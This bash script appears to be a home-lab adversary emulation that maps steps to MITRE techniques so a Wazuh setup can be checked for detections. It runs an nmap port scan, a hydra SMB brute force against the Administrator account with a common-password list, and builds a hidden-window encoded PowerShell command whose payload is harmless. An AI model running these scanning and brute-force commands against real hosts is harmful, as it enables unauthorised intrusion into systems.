#!/usr/bin/env bash
# ==============================================================================
# Controlled Adversary Emulation Script (For Isolated Home Lab Testing Only)
# Target: Windows Endpoint (192.168.56.101)
# Attacker: Kali Linux (192.168.56.102)
# ==============================================================================

TARGET_IP="192.168.56.101"

echo "[*] Phase 1: Network Reconnaissance (MITRE T1046)..."
nmap -sS -Pn -p 21,22,80,135,139,445,3389,5985 --max-rate 50 "$TARGET_IP"

echo "[*] Phase 2: SMB Brute Force Simulation (MITRE T1110.001)..."
echo -e "Password123\nAdmin@123\nWelcome1\nSummer2026!\nQwerty12345\nP@ssw0rd1\nLetMeIn2026" > /tmp/lab_wordlist.txt
hydra -l Administrator -P /tmp/lab_wordlist.txt smb://"$TARGET_IP" -t 4 -f || true
rm -f /tmp/lab_wordlist.txt

echo "[*] Phase 3: Encoded PowerShell Payload Generation (MITRE T1059.001)..."
PAYLOAD='Write-Output "SOC-Lab-Telemetry-Test: Simulated CobaltStrike Beacon Check-in"'
ENCODED=$(echo -n "$PAYLOAD" | iconv -t UTF-16LE | base64 -w 0)
echo "[+] Run this safe telemetry test command on Windows Endpoint:"
echo "    powershell.exe -NoProfile -WindowStyle Hidden -EncodedCommand $ENCODED"

echo "[*] Simulation sequence complete. Inspect Wazuh Dashboard for Rules 100101-100104."
